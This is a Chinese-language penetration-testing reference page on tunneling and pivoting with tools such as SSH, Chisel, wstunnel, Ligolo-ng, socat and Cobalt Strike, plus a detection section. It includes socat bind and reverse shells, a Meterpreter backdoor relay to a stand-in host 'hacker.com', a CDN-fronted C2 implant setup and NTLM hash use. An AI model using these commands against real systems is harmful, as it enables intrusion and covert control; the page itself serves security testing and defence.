# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>隧道与端口转发

{{#include ../banners/hacktricks-training.md}}

要通过公共中继发布本地 HTTP 或 TCP 服务，请参阅[将本地服务暴露到互联网](expose-local-to-the-internet.md)。本章介绍主机之间的转发与跳转。

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmap 提示

> [!WARNING]
> Nmap 的代理支持仅限于 TCP 连接，不影响 ping、端口或操作系统检测扫描。当扫描器位于 SOCKS 代理后方时，**禁用主机发现**（`-Pn`），并使用**TCP connect 扫描**（`-sT`）。<sup>[[5]](#references)</sup>

## **Bash**

**主机 -> 跳板机 -> 内部主机A -> 内部主机B**

最后一条命令使用 Evil-WinRM 的 `-u` 和 `-i` 选项指定账户和 WinRM 主机；其默认 WinRM 端口为 5985。<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH 可以通过加密通道转发 X11 连接、任意 TCP 端口和 Unix 域套接字。<sup>[[6]](#references)</sup>

SSH 图形连接（X）

`-Y` 启用受信任的 X11 转发，`-C` 则请求压缩转发的数据。<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>远程 Port2Port 转发

在 SSH 服务器上打开新端口 --> 其他端口

远程（`-R`）转发在 SSH 服务器上监听，并连接到本地端；显式指定的绑定地址决定哪些网络接口可以访问该监听端口。<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### <span class="translation-source-anchor" id="port2port"></span>Port2Port 转发

本地端口 --> 受控主机（SSH）--> 第三台主机:端口

本地（`-L`）转发在客户端监听，并从 SSH 服务器端连接到目标地址。<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>端口到主机网络（proxychains）

本地端口 --> 受控主机（SSH）--> 任意位置

动态（`-D`）转发会创建一个本地 SOCKS4/SOCKS5 监听端口，其连接从远程端发起。<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>使用 ProxyJump 多跳

`-J`/`ProxyJump` 可通过一个或多个以逗号分隔的跳板主机连接到目标。转发选项仍属于最终的 SSH 连接，因此下方的 SOCKS 监听器会从 `internal-target` 连接目标，而不是从第一台堡垒机连接。这样就无需登录跳板主机并在其上启动第二个 SSH 客户端。<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

跳板机的主机专属选项应放在 `~/.ssh/config` 中；为目标主机指定的命令行配置不会自动应用于中间主机。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>反向端口转发

这适用于通过 DMZ 从内部主机获取反向 Shell：

服务器的 `GatewayPorts` 设置控制远程转发是否可以绑定到回环地址以外的地址；其默认值为 `no`。<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPN 隧道

此基于 root 的示例会在两台主机上创建隧道设备。服务器必须允许 tun 转发，所选账户也必须有权访问 tun 设备；在此使用 `root` 账户的一种方式是设置 `PermitRootLogin yes`。<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

在服务器端启用转发

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

在客户端设置新路由

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **安全性 – Terrapin 攻击 (CVE-2023-48795)**  
> OpenSSH 9.6 添加了严格 KEX 扩展，以应对 Terrapin 对传输早期阶段完整性的攻击。尽可能更新两端，并按照供应商对旧版实现的指导操作；不要想当然地认为转发通道仅凭版本号就能得到保护。<sup>[[8]](#references)</sup>

## SSHUTTLE

你可以通过主机使用 **ssh** 将所有**流量** **隧道转发**到某个**子网**。\
例如，转发所有发往 10.10.10.0/24 的流量

`sshuttle` 可通过 SSH 提供透明代理，并支持选择子网和自定义 SSH 命令，如下所示。<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

使用私钥连接

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploit 的 `portfwd` 支持本地和远程转发，而其 SOCKS 代理模块旨在与会话路由或 `autoroute` 配合使用；在这些示例中，默认监听端口为 1080。<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### <span class="translation-source-anchor" id="port2port-1"></span>Port2Port 转发

本地端口 --> 已攻陷主机（活动会话）--> 第三台主机:端口

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

另一种方式：

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Cobalt Strike 的 Beacon 可以通过 Beacon 中继 SOCKS4a/SOCKS5 连接；`rportfwd` 在已攻陷主机上绑定，而 `rportfwd_local` 则从 Cobalt Strike 客户端发起与目标的连接。<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>SOCKS 代理

在 Team Server 上为需要通过 Beacon 路由流量的接口开放一个端口。<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> 在这种情况下，**端口是在 Beacon 主机上开放的**，而不是 Team Server 上；流量会发送到 Team Server，再从那里转发到指定的主机:端口。<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

反向端口转发手册说明了以下行为：<sup>[[14]](#references)</sup>

- Beacon 的反向端口转发旨在**将流量隧道传输到 Team Server，而非在各个计算机之间中继**。
- 流量会**封装在 Beacon 的 C2 流量中传输**，包括 P2P 链路。
- 使用高位端口通常可以避开特权端口限制，但仍受目标操作系统策略和现有监听程序的影响。

### <span class="translation-source-anchor" id="rport2port-local"></span>本地 rPort2Port

> [!WARNING]
> 在这种情况下，**端口是在 Beacon 主机上开放的**，而不是 Team Server 上；**流量会发送到 Cobalt Strike 客户端**（而非 Team Server），再从那里转发到指定的主机:端口。<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>使用 yggstack 的 Yggdrasil 用户态覆盖网络

[Yggstack](https://github.com/yggdrasil-network/yggstack) 无需 TUN 接口或管理员权限，即可加入 Yggdrasil 的加密 IPv6 网状网络。它提供本地 SOCKS5 监听器，用于连接覆盖网络，并支持双向 TCP 转发。<sup>[[64]](#references)</sup>枢纽必须能够访问已配置的对等节点， 操作员端点也必须加入网状网络，才能访问其覆盖网络地址。<sup>[[65]](#references)</sup>

生成配置，并在其 `Peers` 部分添加一个可访问的对等节点 URI， 然后选择 SOCKS 监听器或远程端口暴露模式。<sup>[[64]](#references)[[65]](#references)</sup>后者会将绑定到 `127.0.0.1:8080` 的服务暴露在该节点 Yggdrasil 地址的 `18080` 端口上，而不是普通互联网中。在公共网状网络中，其他覆盖网络节点可能可以访问暴露的服务，因此对等节点连接并不构成访问控制边界。<sup>[[64]](#references)[[66]](#references)</sup>以下命令是对同一节点的不同运行方式。<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Go 代理可以嵌入用户态协议栈，而不是启动单独的 `yggstack` 进程。ESET 记录了一种实现：每次启动时都会生成新的 Ed25519 身份，从而更改其覆盖网络 IPv6 地址；同时将 `NodeInfo` 设为空，并启用 `NodeInfoPrivacy`，以限制披露的节点元数据。它通过网状网络中的 HTTPS 端点进行通信，并可通过其覆盖网络地址暴露本地 TCP 监听器。<sup>[[64]](#references)[[67]](#references)</sup>

覆盖网络可以让普通出口流量视角难以辨别最终目的地，但无法隐藏对等节点连接，也无法隐藏直接对等节点可见的源 IP。Yggdrasil 不提供匿名性。<sup>[[66]](#references)[[67]](#references)</sup>有关加密传输与匿名性的区别，请参阅[网络隐私与匿名连接](../privacy/network-privacy-and-anonymous-connectivity.md)。

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat：无需账户的用户态 TCP 转发

Tailcat 使用 Tailscale 的 WireGuard/NAT 穿透/DERP 数据平面，但不使用 Tailscale 控制平面。它既不需要 Tailscale 帐户，也不需要管理员权限，而且不会安装主机路由或更改 DNS。与 [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) 或进程内的 [BOFScale tailnet](#bofscale---cdn-fronted-in-process-tailnet) 不同，服务器会通过带外方式共享一个 *tailcat 地址*。客户端使用该地址连接到远程节点上提供服务的端口。<sup>[[62]](#references)</sup>

对于远程节点上已在端口 `4444` 监听的 TCP 服务，请在该节点上启动 `serve`，并将其打印出的地址传给客户端上的 `forward`。第二条命令默认绑定到 `127.0.0.1:18080`，因此只支持普通 TCP 套接字的本地进程可以连接到该环回端口，同时 Tailcat 会将其流量转发到远程端口 `4444`。<sup>[[62]](#references)</sup> 这些端口号并非 Tailcat 专用。<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

该地址包含服务器的 WireGuard 公钥，并且在当前版本中默认还包含一个预共享密钥。请将其视为凭据：不受限制的服务器会接受任何知道该地址的对等端。服务器退出后，临时地址便会失效。保存的 `default` 密钥会让普通的 `serve` 在后续运行时复用稳定地址，因此请检查启动消息；如果地址可能泄露，请使用 `serve --allow` 限制客户端。<sup>[[62]](#references)</sup>

连接可以使用直连 UDP 路径或 DERP 中继。这样就不必使用专用 C2 域名，但网络活动仍然会留下痕迹。<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - CDN 前置的进程内 tailnet

[BOFScale](https://github.com/NetSPI/BOFscale) 在 Windows C2 植入程序内运行经过修改的 Tailscale 覆盖网络，无需安装 TUN 驱动程序或服务。它由三个组件构成：异步 CGo `c-shared` `tailscaled` BOF-PE、一个调用本地 API 的小型 C++ BOF-PE，以及一个异步 `socksportfwd` TCP-to-SOCKS5 桥接程序。<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>兼容 CDN 的 TS2021 和 DERP

Tailscale 通常使用专有的 HTTP 升级机制来传输基于 Noise 的 TS2021 控制通道和 DERP 中继流量。BOFScale 保留这些字节流，但将它们封装在 RFC 6455 WebSocket 中，并使用 `Sec-WebSocket-Protocol: ts2021` 或 `derp`，这样由操作员控制的 Headscale/DERP 源站就可以置于只接受标准 WebSocket 升级请求的 CDN 之后。经过修补的客户端在 HTTP `500` 后会通过 WebSocket 重试 TS2021，在 HTTP `426` 后会重试 DERP，并让 DERP WebSocket 拨号器遵循主机代理配置；BOF 会设置 `TS_DEBUG_DERP_WS_CLIENT=1`，以跳过已知会失败的首次尝试。<sup>[[53]](#references)[[54]](#references)</sup>

CDN 和源站代理必须保留 `/ts2021` 与 `/derp` 的 WebSocket 升级请求，将 `/key` 作为普通 HTTP 转发，并禁用内部读写超时，因为中继会话可能无限期保持打开状态。随附的 Headscale 配置启用了 `verify_clients`，只发布操作员内嵌的 DERP 映射，并将 `derp.urls` 留空，以防回退到由 Tailscale 运营的中继。<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>进程内守护进程和命名管道控制

除非另行指定，否则 BOF 入口点会使用 `tailscaled`、`-tun=userspace-networking`、`-state mem:` 和 `-no-logs-no-support` 启动守护进程，然后创建一个以 UUID 命名的管道。它通过操作系统管道将 Go 标准输出/标准错误重定向到 Beacon 输出 API，因此完整的守护进程和 Go 运行时会常驻内存，但状态和日志不会写入 Tailscale 目录。<sup>[[53]](#references)[[54]](#references)</sup>

轻量级客户端通过该管道复现 Tailscale 的 HTTP/1.0 本地 API。它使用 `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` 打开管道，因为守护进程的 `safesocket` 层会模拟管道客户端、发送 `Tailscale-Cap: 125`，并将本地 API 映射到 `up`、`down`、`status`、路由通告和关闭操作。<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> 让守护进程关闭后，不要卸载手动映射的 Go BOF-PE：运行时和垃圾回收器 goroutine 可能仍在已被加载器解除映射的内存中执行。请在一次性进程中运行 `tailscaled`，并终止该进程以完成最终清理。<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>通过用户态 SOCKS5 转发源自主机的流量

入站 tailnet 连接和通告的子网路由可在用户态网络堆栈中正常工作，但受控主机上的普通进程没有通往覆盖网络的操作系统路由。因此，`socksportfwd` 会在面向受害主机的 TCP 端口上监听， 与守护进程的 `0.0.0.0:1080` 监听器协商 SOCKS5 `NO AUTH`，针对 tailnet 目标发送 `CONNECT` 请求，并异步双向转发流量。目标为 MagicDNS 名称时，它会使用 `ATYP_DOMAIN`，让 `tailscaled` 解析该名称，而不将其暴露给 Windows 解析器。<sup>[[53]](#references)[[54]](#references)</sup>

下面展示了一个最简操作流程；操作员节点和植入程序都必须使用打过补丁的二进制文件，因为原版 Tailscale 无法通过这种 CDN 设计进行通信。<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

本地转发可以将表面上的身份验证监听器与中继工具分开：诱使一台机器向受控主机绑定的端口进行身份验证，再通过 tailnet 将流量转发到 `ntlmrelayx`， 然后继续中继到 AD CS、LDAP、HTTP、SMB 或其他兼容目标。请参阅[WebDAV NTLM 强制身份验证](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie)和 [ESC8 中继到 AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)，了解针对具体漏洞的操作阶段；BOFScale 仅负责传输。<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>检测

应综合多项线索进行排查，而不要依赖单一的弱指标：在通常不使用 Go 的进程中发现 Go 运行时、具有宽松 SDDL `D:(A;;GA;;;WD)` 的 UUID 管道、异常的 `0.0.0.0:1080` SOCKS 监听器，以及持续时间很长的、连接到 CDN 地址的 TLS WebSocket。在进行 TLS 检查时，如果进程所属方并非获准的 `tailscaled` 服务，则应将 `Sec-WebSocket-Protocol: derp` 或 `ts2021` 标记出来。仓库中的 `bofscale.yar` 规则为全部三个 BOF-PE 组件提供了内存特征签名。<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

该项目提供了多个 Web 隧道端点，例如 `tunnel.aspx`、`tunnel.ashx`、`tunnel.jsp` 和 `tunnel.php`；启动本地代理前，请先上传一个受支持的端点。<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

你可以从[https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
的发布页面下载。Chisel 通过 SSH 保护的连接，使用 HTTP 传输 TCP/UDP 流量；请使用兼容的客户端和服务器构建版本，并确认所选发布版本的命令语法。<sup>[[16]](#references)</sup>

### SOCKS

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>端口转发

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) 可通过 WebSocket、HTTP/2 或 WebTransport（基于 QUIC 的 HTTP/3）传输静态或动态转发。当前构建版本支持 TCP、UDP、Unix 套接字、stdio、SOCKS5、HTTP 代理，以及 Linux 透明代理监听器，支持正向和反向模式。<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>反向 SOCKS5 枢轴

在攻击者一侧运行服务器，并使用 `-R` 使枢轴向外连接。此方向下，SOCKS5 监听器创建在**服务器**上，而请求的连接则从**客户端/枢轴**网络发起。<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

反向静态转发使用相同的方向。例如，以下命令会将枢轴可访问的 `10.10.10.20:445` 暴露在攻击者回环地址的端口 `8445` 上：<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>出站流量与传输细节

- 在客户端添加 `-p http://user:pass@proxy:8080`，即可通过显式 HTTP 代理。使用 `socks5h://127.0.0.1:1080` 的客户端（例如 `curl`），或在应用程序中启用代理 DNS，以便在隧道另一端解析内部名称，而不是将其泄露给本地解析器。<sup>[[52]](#references)</sup>
- `wss://` 表示使用 TLS 保护的 WebSocket。`https://` 客户端会选择 HTTP/2，但反向代理/CDN 的缓冲或 HTTP/1 转换通常会破坏双向流；测试此模式时，应直接公开 wstunnel 服务器。<sup>[[52]](#references)</sup>
- `wts://` 表示使用 QUIC 的 WebTransport。使用 `--enable-webtransport`（或 `wts://` 监听 URL）启动服务器，并允许监听端口上的 UDP 流量。此模式无法穿过传统的 HTTP `CONNECT` 代理，因为该代理承载的是 TCP。<sup>[[52]](#references)</sup>

> [!WARNING]
> 上游项目警告，不要将其内置的自签名证书视为隐私保护。建议使用有效的自定义证书并启用 `--tls-verify-certificate`（或 mTLS）；除非有意开放远程访问，否则应将代理监听器绑定到回环地址；需要保密时，应通过隧道传输本身已安全的协议。<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ligolo-ng 快速入门文档介绍了在代理上创建 TUN 接口、验证代理程序的证书指纹，以及为隧道网络设置路由。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>隧道

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>代理程序绑定与监听

Ligolo-ng 可以在代理程序上添加监听器，将流量转发到代理端地址；其保留的 `240.0.0.0/4` 地址段可通过路由配置，用于访问代理程序本地服务。<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>访问代理程序的本地端口

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot 从受害端启动反向隧道，并在攻击者的回环地址上公开 SOCKS4 代理；其 README 还介绍了 NTLM 代理凭据和哈希选项。<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

通过 **NTLM 代理** 枢转

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat 可组合 `TCP-LISTEN`、`EXEC`、`SOCKS4A`、`OPENSSL` 和 `PROXY` 等地址类型；以下示例组合使用了这些文档所述的端点。<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>绑定 Shell

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>反向 Shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### <span class="translation-source-anchor" id="port2port-2"></span>Port2Port 转发

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>通过 socks 进行 Port2Port 转发

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>通过 SSL Socat 转发 Meterpreter

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

你可以使用 socat 文档中介绍的 `PROXY` 地址类型，通过**无需身份验证的代理**进行转发：在受害者的控制台中执行此命令，替代上一条命令。<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>SSL Socat 隧道

**/bin/sh 控制台**

在两端创建证书：客户端和服务器端

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>远程 Port2Port 转发

将本地 SSH 端口（22）连接到攻击者主机的 443 端口

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink 是 PuTTY 的命令行连接工具，提供类似于 `ssh` 的 SSH 转发选项。<sup>[[22]](#references)</sup>

SSH 端口使用大写的 `-P`。保留 `-pw` 是为了兼容，但它会将密码暴露在进程列表中；请尽可能使用密钥身份验证或 `-pwfile`。<sup>[[22]](#references)[[23]](#references)</sup>

由于此二进制文件将在受害者主机上执行，且它是 SSH 客户端，因此请开放 SSH 服务和端口以接受反向连接；以下命令使用 `-R` 将本地可访问的端口转发到攻击者的机器。<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### <span class="translation-source-anchor" id="port2port-3"></span>Port2Port 转发

创建或更改持久化的 `portproxy` 规则时，请使用具有主机所需权限的上下文。Microsoft 文档介绍了下文使用的 `v4tov4` 添加、显示和删除命令格式。<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>通过计划任务部署 `portproxy`

如果有管理员凭据，可以通过远程任务计划程序执行来安装原生转发规则，而无需上传专用中继程序。例如，[Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) 可以使枢纽在 TCP/443 端口监听，并将连接中继到内部 SMB 服务。<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

